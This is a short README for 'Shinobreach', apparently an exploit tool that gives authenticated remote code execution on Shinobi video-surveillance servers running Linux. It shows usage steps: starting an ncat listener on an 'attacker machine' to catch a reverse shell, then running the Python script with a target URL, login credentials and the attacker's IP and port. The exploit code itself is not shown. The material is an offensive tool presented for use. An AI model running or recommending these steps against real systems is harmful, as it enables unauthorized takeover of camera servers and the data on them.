# Shinobreach 🥷💀

Authenticated RCE in Shinobi on Linux.

![Demo](demo.gif)

## ▶️ Usage

Be sure to start a Ncat listener on your attacker machine prior to running the script:
```bash
nc -nlvp 4242
```

To run the script:
```bash
python3 shinobreach.py --target http://192.168.X.X:8080 --email user@shinobi.video --password pass --ip 192.168.X.X --port 4242
```

## ⚙️ Configuration

Included 'requirements.txt'

```
pip3 install -r requirements.txt
```
